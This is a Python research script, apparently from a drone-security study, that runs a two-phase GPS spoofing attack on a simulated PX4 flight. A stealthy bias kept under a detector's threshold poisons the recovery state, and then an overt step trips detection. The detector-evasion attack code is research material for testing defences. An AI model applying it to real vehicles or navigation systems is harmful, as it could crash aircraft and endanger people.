#!/usr/bin/env python3
"""Two-tier GPS spoof for RQ1: a STEALTHY phase followed by an OVERT phase.

The RQ1 attack is always two-phase:

  Phase 1 -- stealth: a small NED offset held UNDER the detector's slack. It is not
    detected, but it quietly drifts the EKF / recovery baseline the whole time, so the
    state the recovery will later trust is already poisoned. (Verified: an 8 m north
    bias sits under SAVIOR's 9 m north slack and never trips its CUSUM.)

  Phase 2 -- overt: a larger NED offset. The STEP from the stealth offset up to the
    overt offset exceeds the slack, so the detector fires and recovery engages -- but
    recovery now rolls back onto the stealth-poisoned state.

Each phase takes its own offset (absolute NED bias, metres) and time (seconds it is
held). Offsets are absolute: phase 2 replaces phase 1's bias, so the detected step is
(overt - stealth).

Built on gps_spoof.GpsSpoofer, so it reuses the HIL_GPS injection and writes the same
attack-window sidecar -- plot_run.py then overlays both phases (a dashed onset line at
the stealth start and another at the overt start).

Run against an ALREADY-flying PX4 (start the flight first, then in another terminal):

    python rq1_spoof.py --stealth-north 8  --stealth-time 15 \
                        --overt-north   20 --overt-time   10 --delay 10

Requires pymavlink (via gps_spoof).
"""

import argparse
import time

from gps_spoof import DEFAULT_EVENTS_PATH, RATE_HZ, GpsSpoofer


def _parse_args():
    p = argparse.ArgumentParser(
        description="Two-tier (stealth then overt) GPS spoof for RQ1.",
        epilog="example: python rq1_spoof.py --stealth-north 8 --stealth-time 15 "
               "--overt-north 20 --overt-time 10 --delay 10",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    g1 = p.add_argument_group("phase 1 -- stealth (offset held under the detector slack)")
    g1.add_argument("--stealth-north", type=float, default=0.0, help="north offset (m)")
    g1.add_argument("--stealth-east", type=float, default=0.0, help="east offset (m)")
    g1.add_argument("--stealth-down", type=float, default=0.0, help="down offset (m, +down)")
    g1.add_argument("--stealth-time", type=float, default=15.0, help="seconds held")

    g2 = p.add_argument_group("phase 2 -- overt (offset whose step past the slack is detected)")
    g2.add_argument("--overt-north", type=float, default=0.0, help="north offset (m)")
    g2.add_argument("--overt-east", type=float, default=0.0, help="east offset (m)")
    g2.add_argument("--overt-down", type=float, default=0.0, help="down offset (m, +down)")
    g2.add_argument("--overt-time", type=float, default=10.0, help="seconds held")

    p.add_argument("--delay", type=float, default=0.0,
                   help="seconds to hold clean after connect before phase 1, to line the "
                        "attack up with a flight phase")
    p.add_argument("--rate", type=float, default=RATE_HZ, help="HIL_GPS send rate (Hz)")
    p.add_argument("--events", default=DEFAULT_EVENTS_PATH,
                   help="attack-window sidecar for the plot; pass '' to disable")
    return p.parse_args()


def main():
    a = _parse_args()
    spoof = GpsSpoofer(rate_hz=a.rate, events_path=(a.events or None))
    spoof.start()
    try:
        if a.delay > 0:
            print(f"spoofer: holding clean for {a.delay:g} s before the attack...")
            time.sleep(a.delay)

        print(f"[phase 1 stealth] N={a.stealth_north:g} E={a.stealth_east:g} "
              f"D={a.stealth_down:g} m for {a.stealth_time:g} s")
        spoof.set_bias(a.stealth_north, a.stealth_east, a.stealth_down)
        time.sleep(a.stealth_time)

        print(f"[phase 2 overt]   N={a.overt_north:g} E={a.overt_east:g} "
              f"D={a.overt_down:g} m for {a.overt_time:g} s "
              f"(step N={a.overt_north - a.stealth_north:+g})")
        spoof.set_bias(a.overt_north, a.overt_east, a.overt_down)
        time.sleep(a.overt_time)

        print("spoofer: attack complete; clearing bias")
    except KeyboardInterrupt:
        print("\nspoofer: interrupted; clearing bias")
    finally:
        spoof.stop()


if __name__ == "__main__":
    main()
